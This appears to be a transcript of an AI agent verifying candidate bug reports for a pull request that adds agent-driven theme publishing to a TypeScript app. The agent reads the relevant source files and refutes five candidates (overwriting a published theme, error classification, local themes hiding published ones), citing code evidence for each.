  Line 2570:             name: "unavailable-inherited-falls-back-to-healthy-peer",

  Line 2594:             name: "explicit-unavailable",

  Line 2602:             name: "inherited-unavailable",

  Line 2691:               testCase.name === "inherited-unavailable"

  Line 2710:               assert.equal(error.code, "provider_unavailable", testCase.name);

  Line 2712:                 testCase.name === "explicit-unavailable" ||

  Line 2713:                 testCase.name === "inherited-unavailable" ||

  Line 2729:                 assert.equal(threadError.code, "provider_unavailable");

  Line 2742:                   "provider_unavailable",

  Line 3722:       assert.equal(error.code, "invalid_request");

  Line 3738:         assert.equal(error.code, "invalid_request");

  Line 4037:       assert.equal(listed.failure.code, "invalid_request");


/work/apps/server/src/mcp/OrchestratorMcpService.activity.test.ts:
  Line 185:                     cause: "Caller unavailable",

  Line 814:     expect(asRef.code).toBe("invalid_request");


/work/apps/server/src/mcp/McpDeviceToolkit.test.ts:
  Line 245: it.effect("rejects unavailable agent access before booting or opening a device", () => {


/work/apps/server/src/mcp/WorktreeMcpService.ts:
  Line 173:         "invalid_request",

  Line 186:         "invalid_request",

  Line 205:         "invalid_request",

  Line 218:           "invalid_request",

  Line 292:               "invalid_request",


/work/apps/server/src/mcp/OrchestratorMcpService.ts:
  Line 252:       return failure("invalid_request", error.message);

  Line 366:           "model_unavailable",

  Line 382:     constraints.push(provider.unavailableReason ?? "Provider driver is unavailable.");

  Line 1089:             Effect.fail(failure("invalid_request", `Project ${projectId} was not found.`)),

  Line 1101:             "invalid_request",

  Line 1325:         (error) => error.code === "provider_unavailable" || error.code === "model_unavailable",

  Line 1354:           "provider_unavailable",

  Line 1382:           "provider_unavailable",

  Line 1394:         "provider_unavailable",

  Line 1400:         "invalid_request",

  Line 1410:         "provider_unavailable",

  L
… (508 more characters in traces.json.gz)
```

## Turn 2

**read** (completed)

```json
{
  "path": "apps/web/src/themePalette.ts",
  "offset": 240,
  "limit": 70
}
```

Output:

```
Read file apps/web/src/themePalette.ts, lines 240-309
240:   for (const listener of customThemeListeners) listener();
241: }
242: 
243: export function invalidateCustomThemes() {
244:   customThemeLibrarySnapshot = null;
245:   notifyCustomThemeListeners();
246: }
247: 
248: const EMPTY_CUSTOM_THEMES: ReadonlyArray<ThemeDefinition> = [];
249: 
250: export function getCustomThemes(): ReadonlyArray<ThemeDefinition> {
251:   const snapshot = getCustomThemeLibrarySnapshot();
252:   return snapshot.status === "ready" ? snapshot.themes : EMPTY_CUSTOM_THEMES;
253: }
254: 
255: function publishedThemeColors(
256:   theme: EnvironmentTheme,
257:   appearance: ThemeAppearance,
258:   colors: Readonly<Record<string, string>> | undefined,
259: ): ThemeColors {
260:   // A variant builds on that appearance's stock defaults: the generator follows
261:   // the seed canvas's luminance, so dark seeds would give a light variant
262:   // unreadable colors.
263:   const base =
264:     appearance === theme.appearance && theme.canvas !== undefined && theme.accent !== undefined
265:       ? createVividThemeColors(appearance, theme.canvas, theme.accent)
266:       : getDefaultThemeColors(appearance);
267:   return { ...base, ...lenientThemeColorOverrides(colors ?? {}) };
268: }
269: 
270: function environmentThemeDefinition(theme: EnvironmentTheme): ThemeDefinition {
271:   const variants: Partial<Record<ThemeAppearance, ThemeColors>> = {};
272:   for (const [variantAppearance, variantColors] of Object.entries(theme.variants ?? {})) {
273:     if (variantAppearance === theme.appearance) continue;
274:     variants[variantAppearance as ThemeAppearance] = publishedThemeColors(
275:       theme,
276:       variantAppearance as ThemeAppearance,
277:       variantColors,
278:     );
279:   }
280: 
281:   return {
282:     id: theme.id,
283:     label: theme.name,
284:     appearance: theme.appearance,
285:     colors: publishedThemeColors(theme, theme.appearance, theme.colors),
286:     ...(Object.keys(variants).length > 0 ? { variants } : {}),
287:     // Only the pure seeded form is guided-generator output. An exported file,
288:     // or seeds carrying explicit role overrides, must open Duplicate in the
289:     // advanced editor -- the guided one regenerates from canvas and accent and
290:     // would discard whatever the machine hand-tuned.
291:     ...(theme.canvas !== undefined &&
292:     theme.accent !== undefined &&
293:     theme.colors === undefined &&
294:     theme.variants === undefined
295:       ? { managed: true }
296:       : {}),
297:     ...(theme.css ? { css: theme.css } : {}),
298:   };
299: }
300: 
301: /**
302:  * Published palettes this client can render. Reserved ids are dropped here rather
303:  * than rendered: a published `t3-iris.json` would show this palette on its
304:  * card while "Use" resolved the built-in, and a published `dark.json` would
305:  * capture everyone whose stored preference is the stock `"dark"`.
306:  */
307: export function publishedThemeDefinitions(
308:   themes: ReadonlyArray<EnvironmentTheme>,
309: ): ReadonlyArray<ThemeDefinition> {
[Output truncated. Continue reading with offset: 310]
```

**read** (completed)

```json
{
  "path": "apps/web/src/themePalette.ts",
  "offset": 1190,
  "limit": 25
}
```

Output:

```
Read file apps/web/src/themePalette.ts, lines 1190-1214
1190:     default:
1191:       return { ...colors, [role]: normalized };
1192:   }
1193: }
1194: 
1195: const BUILT_IN_THEME_DEFINITIONS: ReadonlyArray<ThemeDefinition> = BUILT_IN_THEMES;
1196: 
1197: export function getThemeDefinition(theme: ThemePreference): ThemeDefinition | null {
1198:   const themeId = themeIdFromPreference(theme);
1199:   return (
1200:     BUILT_IN_THEME_DEFINITIONS.find((definition) => definition.id === themeId) ??
1201:     getCustomThemes().find((definition) => definition.id === themeId) ??
1202:     getEnvironmentThemes().find((definition) => definition.id === themeId) ??
1203:     null
1204:   );
1205: }
1206: 
1207: export function themeAllowsSidebarArtwork(theme: ThemePreference): boolean {
1208:   const themeId = themeIdFromPreference(theme);
1209:   return (
1210:     BUILT_IN_THEME_DEFINITIONS.find((definition) => definition.id === themeId)?.sidebarArtwork ===
1211:     true
1212:   );
1213: }
1214: 
[Output truncated. Continue reading with offset: 1215]
```

**read** (completed)

```json
{
  "path": "apps/server/src/mcp/threadAccess.ts",
  "offset": 35,
  "limit": 30
}
```

Output:

```
Read file apps/server/src/mcp/threadAccess.ts, lines 35-64
35:       shell === null || shell.deletedAt !== null
36:         ? message
37:         : `${message} Did you mean \`${prefixed}\`?`,
38:   });
39: });
40: 
41: export const unavailable = () =>
42:   new OrchestratorMcpFailure({
43:     code: "orchestration_error",
44:     message: "The operation could not be completed.",
45:   });
46: 
47: export const dispatchFailure = (
48:   error: OrchestratorV2Error | ThreadManagement.ThreadManagementProviderInstanceDisabledError,
49: ) =>
50:   error._tag === "ThreadManagementProviderInstanceDisabledError" ||
51:   error._tag === "OrchestratorRuntimeModeAboveCeilingError" ||
52:   error._tag === "OrchestratorProviderSelectionBusyError"
53:     ? new OrchestratorMcpFailure({ code: "invalid_request", message: error.message })
54:     : (error._tag === "OrchestratorDispatchError" ||
55:           error._tag === "OrchestratorCommandRejectedError") &&
56:         typeof error.cause === "string" &&
57:         error.cause.length > 0
58:       ? new OrchestratorMcpFailure({
59:           code: "orchestration_error",
60:           message: Array.from(error.cause).slice(0, 1000).join(""),
61:         })
62:       : unavailable();
63: 
64: export interface CallerLimits {
[Output truncated. Continue reading with offset: 65]
```

## Turn 3

Thinking:

```
I'm looking at the not-published case, where the message points to a full or unwritable themes directory while the agent still gets an invalid_request label. That looks like a mislabel rather than a real defect, since the message itself is clear about the directory problem. The skip-on-count-limit case muddies it a bit, but I'm leaning toward calling this one refuted and minor.

I'm checking whether the local custom theme collisions are new or were already possible before this change. The environment themes were already around through the CLI, so I want to see whether the CLI sets the default theme the same way, and how custom theme IDs are generated, in case they can't clash with agent-chosen IDs.


```

**grep** (completed)

```json
{
  "pattern": "createThemeId|function .*ThemeId|id: `",
  "path": "apps/web/src/themePalette.ts"
}
```

Output:

```
Found 3 matches
/work/apps/web/src/themePalette.ts:
  Line 117: function isThemeId(value: unknown): value is string {

  Line 344: export function isReservedThemeId(themeId: string): boolean {

  Line 389: function normalizeThemeId(themeId: string): string {

```

## Turn 4

**read** (completed)

```json
{
  "path": "apps/web/src/themePalette.ts",
  "offset": 300,
  "limit": 130
}
```

Output:

```
Read file apps/web/src/themePalette.ts, lines 300-429
300: 
301: /**
302:  * Published palettes this client can render. Reserved ids are dropped here rather
303:  * than rendered: a published `t3-iris.json` would show this palette on its
304:  * card while "Use" resolved the built-in, and a published `dark.json` would
305:  * capture everyone whose stored preference is the stock `"dark"`.
306:  */
307: export function publishedThemeDefinitions(
308:   themes: ReadonlyArray<EnvironmentTheme>,
309: ): ReadonlyArray<ThemeDefinition> {
310:   return themes
311:     .filter((theme) => {
312:       if (isReservedThemeId(theme.id)) return false;
313:       if (theme.canvas !== undefined && theme.accent !== undefined) return true;
314:       const otherAppearance = theme.appearance === "dark" ? "light" : "dark";
315:       return [theme.colors, theme.variants?.[otherAppearance]].some(
316:         (colors) =>
317:           colors !== undefined && Object.keys(lenientThemeColorOverrides(colors)).length > 0,
318:       );
319:     })
320:     .map(environmentThemeDefinition);
321: }
322: 
323: // Every reconnect snapshot delivers a fresh but usually identical array; keeping the
324: // previous one skips regenerating palettes and repainting the document for it.
325: const publishedThemesAtom = Atom.make((get): ReadonlyArray<EnvironmentTheme> => {
326:   const next = get(themeServerEnvironmentThemesAtom);
327:   const previous = Option.getOrNull(get.self<ReadonlyArray<EnvironmentTheme>>());
328:   return previous !== null && Equal.equals(previous, next) ? previous : next;
329: }).pipe(Atom.withLabel("web-published-environment-themes"));
330: 
331: /**
332:  * The environment's palettes are not saved: they are republished by the server
333:  * on every change and would go stale the moment the machine's theme moved on.
334:  * Kept alive because theme lookups read it outside React on every repaint.
335:  */
336: export const environmentThemeDefinitionsAtom = Atom.make((get) =>
337:   publishedThemeDefinitions(get(publishedThemesAtom)),
338: ).pipe(Atom.keepAlive, Atom.withLabel("web-environment-theme-definitions"));
339: 
340: function getEnvironmentThemes(): ReadonlyArray<ThemeDefinition> {
341:   return appAtomRegistry.get(environmentThemeDefinitionsAtom);
342: }
343: 
344: export function isReservedThemeId(themeId: string): boolean {
345:   return RESERVED_THEME_IDS.has(themeId);
346: }
347: 
348: export function getStoredCustomThemeCollection(
349:   collectionId: string,
350: ): ReadonlyArray<ThemeDefinition> {
351:   return readWritableCustomThemeLibrary().themes.filter(
352:     (theme) => theme.collection?.id === collectionId,
353:   );
354: }
355: 
356: export function subscribeToCustomThemes(listener: () => void): () => void {
357:   customThemeListeners.add(listener);
358:   const unsubscribeEnvironment = subscribeAtomChanges(environmentThemeDefinitionsAtom, () =>
359:     listener(),
360:   );
361:   if (typeof window === "undefined") {
362:     return () => {
363:       customThemeListeners.delete(listener);
364:       unsubscribeEnvironment();
365:     };
366:   }
367:   const handleStorage = (event: StorageEvent) => {
368:     if (event.key === CUSTOM_THEMES_STORAGE_KEY || event.key === null) {
369:       invalidateCustomThemes();
370:     }
371:   };
372:   window.addEventListener("storage", handleStorage);
373: 
374:   return () => {
375:     customThemeListeners.delete(listener);
376:     unsubscribeEnvironment();
377:     window.removeEventListener("storage", handleStorage);
378:   };
379: }
380: 
381: const LEGACY_THEME_ID_ALIASES: Readonly<Record<string, string>> = {
382:   [LEGACY_T3_CHAT_DARK_THEME_ID]: T3_CHAT_THEME_ID,
383:   "t3-grove": GROVE_THEME_ID,
384:   "t3-ocean": OCEAN_THEME_ID,
385:   "t3-ember": EMBER_THEME_ID,
386:   "t3-iris": IRIS_THEME_ID,
387: };
388: 
389: function normalizeThemeId(themeId: string): string {
390:   return LEGACY_THEME_ID_ALIASES[themeId] ?? themeId;
391: }
392: 
393: export functio
… (1564 more characters in traces.json.gz)
```

## Turn 5

Thinking:

```
I'm wondering how custom theme ids get generated, so I'll search for createCustomThemeDefinition and check whether the id is built by slugifying the label.


```

**grep** (completed)

```json
{
  "pattern": "export function (createCustomTheme|saveCustomTheme|createThemeDefinition|slug)|toLowerCase\\(\\)\\.replace",
  "path": "apps/web/src"
}
```

Output:

```
Found 9 matches
/work/apps/web/src/components/pullRequest/PullRequestTimelineTab.tsx:
  Line 178:   const words = value.toLowerCase().replaceAll("_", " ").replaceAll("-", " ");


/work/apps/web/src/components/pullRequest/PullRequestSummaryTab.tsx:
  Line 170:   const words = state.toLowerCase().replace(/_/g, " ");


/work/apps/web/src/components/pullRequest/pullRequestDetail.logic.ts:
  Line 394:   switch (reviewState?.trim().toLowerCase().replaceAll("_", "-")) {


/work/apps/web/src/components/chat/NativeChildWorkDialog.tsx:
  Line 25:   const words = type.toLowerCase().replaceAll("_", " ");


/work/apps/web/src/components/chat/composerPromptHistory.ts:
  Line 60:     const label = `@${match[1]!.trim().toLowerCase().replace(/\s+/g, "-")}:${match[2]}`;


/work/apps/web/src/projectIconOptions.ts:
  Line 65:   const normalized = query.trim().toLowerCase().replaceAll(/\s+/g, "-");


/work/apps/web/src/lib/utils.ts:
  Line 28:   return value.normalize("NFKD").replace(/\p{M}/gu, "").toLowerCase().replace(/\s+/g, " ").trim();


/work/apps/web/src/components/files/pdfLayout.ts:
  Line 114:   const needle = query.toLowerCase().replace(/\s+/g, " ");

  Line 126:   const needle = query.toLowerCase().replace(/\s+/g, " ");

```

## Turn 6

**grep** (completed)

```json
{
  "pattern": "id: (createId|randomUUID|`custom|crypto|makeThemeId|uniqueThemeId)|function (createCustom|addCustomTheme|saveTheme|upsertCustomTheme|createThemeFromFile)",
  "path": "apps/web/src"
}
```

Output:

```
Found 10 matches
/work/apps/web/src/speech/voiceConsent.ts:
  Line 66:   replaceChoice(destination ? { id: randomUUID(), destination } : "off");

  Line 73:   const pending = { id: randomUUID(), destination };


/work/apps/web/src/components/chat/useComposerAttachmentIntake.ts:
  Line 207:           id: randomUUID(),

  Line 247:       id: randomUUID(),


/work/apps/web/src/components/chat/useComposerContextImport.ts:
  Line 361:           const draft = conflicts ? { ...imported, id: randomUUID() } : imported;

  Line 370:           const comment = conflicts ? { ...imported, id: randomUUID() } : imported;

  Line 383:           const annotation = conflicts ? { ...imported, id: randomUUID() } : imported;


/work/apps/web/src/components/settings/DeviceSourcesSettings.tsx:
  Line 535:               host: { kind: "ssh", id: randomUUID(), label: "", target: "" },


/work/apps/web/src/components/chat/chatViewSend.ts:
  Line 232:         id: randomUUID(),


/work/apps/web/src/components/chat/ChatComposer.tsx:
  Line 3098:           id: randomUUID(),

```

## Turn 7

**grep** (completed)

```json
{
  "pattern": "id:",
  "path": "apps/web/src/themePalette.ts"
}
```

Output:

```
Found 6 matches
/work/apps/web/src/themePalette.ts:
  Line 59: export type ThemeCollection = Readonly<{ id: string; label: string }>;

  Line 62:   id: string;

  Line 134:     ? { id: value.id, label: value.label.trim() }

  Line 186:     id: value.id,

  Line 282:     id: theme.id,

  Line 1546:     id: canonicalTheme.id,

```

## Turn 8

**grep** (completed)

```json
{
  "pattern": "createThemeId|themeIdFor|ThemeId\\(|id: (?:themeId|nextId|newId|uniqueId)",
  "path": "apps/web/src/components/settings"
}
```

Output:

```
Found 1 matches
/work/apps/web/src/components/settings/ProviderSettingsForm.test.ts:
  Line 93:     values.map((value) => ({ id: nextId++, value }));

```

## Turn 9

**grep** (completed)

```json
{
  "pattern": "\\bid\\b",
  "path": "apps/web/src/components/settings/ThemeEditorPanel.tsx"
}
```

Output:

```
Found 39 matches
/work/apps/web/src/components/settings/ThemeEditorPanel.tsx:
  Line 55:   id: string;

  Line 62:   id: string;

  Line 67:     id: "foundation",

  Line 71:         id: "background",

  Line 76:       { id: "surface", label: "Surface", role: "surface", roles: ["surface"] },

  Line 78:         id: "raised-surface",

  Line 84:         id: "overlay",

  Line 90:         id: "text",

  Line 96:         id: "muted-text",

  Line 109:         id: "border",

  Line 114:       { id: "input", label: "Input", role: "input", roles: ["input"] },

  Line 118:     id: "brand-content",

  Line 122:         id: "subtle-surface",

  Line 128:         id: "highlight-surface",

  Line 134:         id: "accent",

  Line 148:         id: "action",

  Line 154:         id: "message-surface",

  Line 160:         id: "code-surface",

  Line 168:     id: "search",

  Line 172:         id: "search-matches",

  Line 178:         id: "current-match",

  Line 186:     id: "context",

  Line 190:         id: "sidebar-background",

  Line 196:         id: "sidebar-controls",

  Line 202:         id: "sidebar-selection",

  Line 208:         id: "terminal-background",

  Line 222:     id: "status",

  Line 226:         id: "error",

  Line 232:         id: "warning",

  Line 307:     removeCustomTheme(retired.id);

  Line 423:             theme.id !== editingTheme?.id &&

  Line 424:             (theme.id === nameTargetId || theme.label.trim().toLowerCase() === normalizedName),

  Line 442:     isEditing || mergeTarget === null ? null : `${mergeTarget.id}:${takenAppearances.join(",")}`;

  Line 801:             id: mergeTarget.id,

  Line 822:             id: editingTheme.id,

  Line 845:             id: mergeTarget.id,

  Line 878:             removeCustomTheme(savedTheme.id);

  Line 995:           key={family.id}

  Line 1026:           <section className="space-y-2" key={group.id}>

```

## Turn 10

**read** (completed)

```json
{
  "path": "apps/web/src/components/settings/ThemeEditorPanel.tsx",
  "offset": 410,
  "limit": 30
}
```

Output:

```
Read file apps/web/src/components/settings/ThemeEditorPanel.tsx, lines 410-439
410:       setUsageCount(null);
411:       setIsInspecting(false);
412:       setError(null);
413:     }
414:   }
415: 
416:   const nameTargetId = themeIdFromName(name);
417:   const normalizedName = name.trim().toLowerCase();
418:   const mergeTarget =
419:     normalizedName === ""
420:       ? null
421:       : (getCustomThemes().find(
422:           (theme) =>
423:             theme.id !== editingTheme?.id &&
424:             (theme.id === nameTargetId || theme.label.trim().toLowerCase() === normalizedName),
425:         ) ?? null);
426:   const takenAppearances = mergeTarget ? getThemeModes(mergeTarget) : [];
427:   // A merge keeps the target's CSS when this draft has none.
428:   const cssForSave = css.trim() ? css : (mergeTarget?.css ?? "");
429:   const editableAppearances = editingTheme ? getThemeModes(editingTheme) : null;
430: 
431:   const appearanceLockReason = (appearance: ThemeAppearance): string | null => {
432:     if (editableAppearances && !editableAppearances.includes(appearance)) {
433:       return `“${editingTheme?.label}” has no ${appearance} palette. Create a theme with the same name to add one.`;
434:     }
435:     if (!isEditing && takenAppearances.includes(appearance)) {
436:       return `“${mergeTarget?.label}” already has a ${appearance} palette.`;
437:     }
438:     return null;
439:   };
[Output truncated. Continue reading with offset: 440]
```

**read** (completed)

```json
{
  "path": "apps/web/src/components/settings/ThemeEditorPanel.tsx",
  "offset": 855,
  "limit": 30
}
```

Output:

```
Read file apps/web/src/components/settings/ThemeEditorPanel.tsx, lines 855-884
855:           }),
856:           ...(mergeTarget.collection ? { collection: mergeTarget.collection } : {}),
857:         });
858:       } else {
859:         savedTheme = installCustomTheme(
860:           parseThemeFile({
861:             version: THEME_FILE_VERSION,
862:             name,
863:             appearance: activeAppearance,
864:             colors: colorsForSave[activeAppearance],
865:             ...(isAdvanced ? {} : { managed: true }),
866:             ...(cssForSave ? { css: cssForSave } : {}),
867:           }),
868:         );
869:       }
870:       if (
871:         !onSaved(savedTheme, {
872:           created: editingTheme === null && mergedAppearance === null,
873:           ...(mergedAppearance ? { mergedAppearance } : {}),
874:         })
875:       ) {
876:         if (!editingTheme && mergedAppearance === null) {
877:           try {
878:             removeCustomTheme(savedTheme.id);
879:           } catch {}
880:         } else if (mergeTarget && mergedAppearance !== null) {
881:           try {
882:             updateCustomTheme(mergeTarget);
883:             if (retiredTheme) installCustomTheme(retiredTheme);
884:           } catch {}
[Output truncated. Continue reading with offset: 885]
```

## Turn 11

Thinking:

```
I'm checking whether this collision already existed before the PR: custom theme ids come from the name, so "Agent Look" becomes "agent-look", and I want to see whether the CLI's `t3 theme set` could set the default theme on server settings.


```

**grep** (completed)

```json
{
  "pattern": "defaultTheme",
  "path": "apps/server/src",
  "limit": 30
}
```

Output:

```
Found 20 matches
/work/apps/server/src/cli/theme.test.ts:
  Line 64:       assert.equal(settings.defaultTheme, "ocean");

  Line 79:       assert.equal(Object.hasOwn(settings, "defaultTheme"), false);

  Line 113:         assert.equal(JSON.parse(NodeFS.readFileSync(devSettings, "utf8")).defaultTheme, "ocean");

  Line 128:       assert.equal(readSettings(baseDir).defaultTheme, "nightfall");

  Line 166:       assert.equal(readSettings(baseDir).defaultTheme, "nightfall");

  Line 207:       assert.equal(Object.hasOwn(readSettings(baseDir), "defaultTheme"), false);


/work/apps/server/src/cli/theme.ts:
  Line 228:           { ...settings, defaultTheme: input.themeId, defaultThemeSetAt: setAt }

  Line 231:               ([key]) => key !== "defaultTheme" && key !== "defaultThemeSetAt",

  Line 484:       const defaultTheme =

  Line 485:         typeof settings.defaultTheme === "string" && settings.defaultTheme.length > 0

  Line 486:           ? settings.defaultTheme

  Line 494:         defaultTheme === null

  Line 496:           : `Environment theme: "${defaultTheme}".\n`,


/work/apps/server/src/mcp/toolkits/theme/handlers.ts:
  Line 22:       const { defaultTheme } = yield* settings.getSettings.pipe(Effect.mapError(unavailable));

  Line 28:         current: defaultTheme,

  Line 53:           defaultTheme: themeId,

  Line 54:           defaultThemeSetAt: DateTime.formatIso(yield* DateTime.now),


/work/apps/server/src/mcp/toolkits/theme/handlers.test.ts:
  Line 80:       expect(yield* Ref.get(patches)).toMatchObject([{ defaultTheme: "agent-look" }]);

  Line 81:       expect((yield* Ref.get(patches))[0]?.defaultThemeSetAt).toMatch(/^\d{4}-/);

  Line 85:       expect((yield* Ref.get(patches)).map((patch) => patch.defaultTheme)).toEqual([

```

## Turn 12

**read** (completed)

```json
{
  "path": "apps/server/src/cli/theme.ts",
  "offset": 150,
  "limit": 200
}
```

Output:

```
Read file apps/server/src/cli/theme.ts, lines 150-349
150:   }
151: }
152: 
153: export class ThemeTargetMissingError extends Schema.TaggedError<ThemeTargetMissingError>()(
154:   "ThemeTargetMissingError",
155:   {},
156: ) {
157:   override get message(): string {
158:     return "Provide a theme id or file, or run `t3 theme clear` to remove the theme.";
159:   }
160: }
161: 
162: const envT3Home = Config.String("T3CODE_HOME").pipe(Config.option);
163: const DEV_STATE_PLACEHOLDER_URL = new URL("http://localhost");
164: 
165: const hasLiveServer = (statePath: string) =>
166:   readPersistedServerRuntimeState(statePath).pipe(
167:     Effect.map((state) => Option.isSome(state) && isProcessAlive(state.value.pid)),
168:     Effect.orElseSucceed(() => false),
169:   );
170: 
171: const resolveThemePaths = Effect.fn(function* (explicitBaseDir: Option.Option<string>) {
172:   const envHome = Option.filter(yield* envT3Home, (value) => value.trim().length > 0);
173:   const configuredBaseDir = Option.orElse(explicitBaseDir, () => envHome);
174:   const baseDir = yield* resolveBaseDir(Option.getOrUndefined(configuredBaseDir));
175:   const userdataPaths = yield* ServerConfig.deriveServerPaths(baseDir, undefined, {
176:     baseDirIsExplicit: Option.isSome(configuredBaseDir),
177:   });
178:   // A dev server with an implicit home keeps its state in `dev`; follow it unless a
179:   // `userdata` server is running too, the same order `t3 pair` checks.
180:   let derivedPaths = userdataPaths;
181:   if (
182:     Option.isNone(configuredBaseDir) &&
183:     !(yield* hasLiveServer(userdataPaths.serverRuntimeStatePath))
184:   ) {
185:     const devPaths = yield* ServerConfig.deriveServerPaths(baseDir, DEV_STATE_PLACEHOLDER_URL);
186:     if (yield* hasLiveServer(devPaths.serverRuntimeStatePath)) derivedPaths = devPaths;
187:   }
188:   return {
189:     settingsPath: derivedPaths.settingsPath,
190:     themesDir: derivedPaths.environmentThemesDir,
191:   };
192: });
193: 
194: /** Propagate read errors to avoid overwriting unread settings with a sparse file. */
195: const readSettingsObject = Effect.fn(function* (settingsPath: string) {
196:   const fs = yield* FileSystem.FileSystem;
197:   const exists = yield* fs
198:     .exists(settingsPath)
199:     .pipe(Effect.mapError((cause) => new ThemeSettingsUnreadableError({ settingsPath, cause })));
200:   if (!exists) return { raw: "", settings: {} };
201: 
202:   const raw = yield* fs
203:     .readFileString(settingsPath)
204:     .pipe(Effect.mapError((cause) => new ThemeSettingsUnreadableError({ settingsPath, cause })));
205:   if (raw.trim().length === 0) return { raw, settings: {} };
206: 
207:   const settings = yield* decodeSettingsJson(raw).pipe(
208:     Effect.mapError((cause) => new ThemeSettingsMalformedError({ settingsPath, cause })),
209:   );
210:   return { raw, settings };
211: });
212: 
213: /** The server's in-process semaphore cannot serialize writes from this process. */
214: const CONCURRENT_WRITE_ATTEMPTS = 5;
215: 
216: const writeDefaultTheme = Effect.fn(function* (input: {
217:   readonly settingsPath: string;
218:   readonly themeId: string;
219: }) {
220:   const fs = yield* FileSystem.FileSystem;
221: 
222:   for (let attempt = 1; ; attempt++) {
223:     const { raw, settings } = yield* readSettingsObject(input.settingsPath);
224:     const setAt = DateTime.formatIso(yield* DateTime.now);
225:     const next =
226:       input.themeId.length > 0
227:         ? // The timestamp lets clients reapply the same theme.
228:           { ...settings, defaultTheme: input.themeId, defaultThemeSetAt: setAt }
229:         : Object.fromEntries(
230:             Object.entries(settings).filter(
231:               ([key]) => key !== "defaultTheme" && key !== "defaultThemeSetAt",
232:             ),
233:           );
234: 
235:     const contents = yield* encodeSettingsJson(next);
236:     const current = yield* fs
237:       .readFileString(input.settingsPath)
238:       .pip
… (4528 more characters in traces.json.gz)
```

## Turn 13

Thinking:

```
I'm checking whether the CLI overwriting published themes is a real bug or intentional. The MCP tool description says the same id updates the theme, and the service docs say it replaces an existing file, so I'll treat replacement as deliberate and rule out candidate 15. I'm also noting that the theme read tool lists published ids, so the agent can see which ids are taken. Next I'm turning to candidates 17 through 19, which involve shadowing.

I'm checking whether the CLI's `t3 theme set` could already shadow a client-local theme with the same id, which would mean the agent path adds nothing new. The agent's read tool only lists published ids, not client-local ones, so the server can't see collisions. I'll look at how the client applies `defaultTheme` and whether it checks for local conflicts first.


```

**grep** (completed)

```json
{
  "pattern": "defaultThemeSetAt|defaultTheme\\b",
  "path": "apps/web/src",
  "include": "*.ts*",
  "limit": 30
}
```

Output:

```
Found 14 matches
/work/apps/web/src/hooks/useDefaultTheme.test.ts:
  Line 7:   defaultTheme: "nightfall",

  Line 8:   defaultThemeSetAt: "2026-08-28T00:00:00.000Z",

  Line 15:     const generation = defaultThemeGeneration(BASE.defaultTheme, BASE.defaultThemeSetAt);

  Line 20:     const applied = defaultThemeGeneration(BASE.defaultTheme, "2026-08-28T00:00:00.000Z");

  Line 23:       defaultThemeSetAt: "2026-08-29T00:00:00.000Z",


/work/apps/web/src/hooks/useDefaultTheme.ts:
  Line 16:   readonly defaultTheme: string;

  Line 17:   readonly defaultThemeSetAt: string;

  Line 21:   if (input.environmentId === null || input.defaultTheme.length === 0) return null;

  Line 22:   const generation = defaultThemeGeneration(input.defaultTheme, input.defaultThemeSetAt);

  Line 50:   const { defaultTheme, defaultThemeSetAt } = appAtomRegistry.get(themeServerSettingsAtom);

  Line 51:   const definition = getThemeDefinition(defaultTheme);

  Line 55:     defaultTheme,

  Line 56:     defaultThemeSetAt,

  Line 63:   if (!setTheme(defaultTheme)) return;

```

## Turn 14

Thinking:

```
I'm treating the collision as pre-existing, since the CLI already reaches it with the same mechanism and the PR only adds another publisher. The precedence in getThemeDefinition is unchanged, so I'm leaning toward refuting it. Still, agent-chosen ids like "agent-look" could clash with local custom themes named from labels, and I want to check that case before settling.

I'm going to refute the collision as pre-existing, since it arises from client-local names and the CLI already reaches it, and the PR only adds another publisher. Agent-chosen ids could still clash with local themes, but the precedence is unchanged design. Items 18 and 19 are the same as 17. On candidate 16, the message itself gives the agent usable guidance, and the "invalid_request" code is a classification issue, not a functional defect, so I'm leaning toward refuting it too.


```

I checked all five candidates against the code. None holds up as a defect introduced by this pull request.

- **15 – overwriting a published theme (refuted):** replacing a theme with the same id is the intended behavior. The tool description says "(the same id updates it)", and the service is documented as "replacing one already there". `t3_theme_read` also lists the published ids, so the agent can see which ones are taken. The existing CLI replaces themes the same way; its rollback copy only covers a failed write.
- **16 – disk failures sent as `invalid_request` (refuted):** the error code is loose, but the message the agent gets names the real cause: "could not be published. The themes directory may be full or not writable." The agent is told it's a server-side problem, so this is about error classification, not wrong behavior.
- **17 – a local theme hiding the published one (refuted as pre-existing):** the mechanism is real. `getThemeDefinition` checks local themes before published ones (`getCustomThemes()…` comes before `getEnvironmentThemes()…`), and local theme ids come from their names, so a clash is possible. But this pull request doesn't touch that order. Before it, `t3 theme set ./file.json` could already publish any id and make it the default, with the same result on a client that has a matching local theme.
- **18 and 19:** these describe the same thing as 17.

```json
{"verdicts": [{"candidate": 15, "verdict": "refuted", "same_as": null, "reason": "Replace-on-same-id is deliberate: the tool description says \"With `theme`, publish it as `themeId` (the same id updates it)\" and the service doc says \"Writes the theme file under `themeId`, replacing one already there.\" t3_theme_read lists published ids so the agent can see which are taken. The existing CLI publish (apps/server/src/cli/theme.ts) also replaces an existing file; its rollback copy only covers a failed write."}, {"candidate": 16, "verdict": "refuted", "same_as": null, "reason": "The error code is loose, but the message the agent receives names the server-side cause: \"not-published\": \"could not be published. The themes directory may be full or not writable.\" This is a matter of error classification and wording, and the message does not mislead the agent into thinking its input was wrong."}, {"candidate": 17, "verdict": "refuted", "same_as": null, "reason": "Pre-existing. The precedence `getCustomThemes().find(...) ?? getEnvironmentThemes().find(...)` in getThemeDefinition (apps/web/src/themePalette.ts:1201-1202) is unchanged by this PR. Before this PR, `t3 theme set ./file.json` could already publish any id and set it as defaultTheme (cli/theme.ts writeDefaultTheme), with the same shadowing on a client that has a local theme with that id. The PR adds another publisher but does not change or worsen the resolution."}, {"candidate": 18, "verdict": "refuted", "same_as": 17, "reason": "Same local-theme shadowing as candidate 17."}, {"candidate": 19, "verdict": "refuted", "same_as": 17, "reason": "Same local-theme shadowing as candidate 17."}]}
```
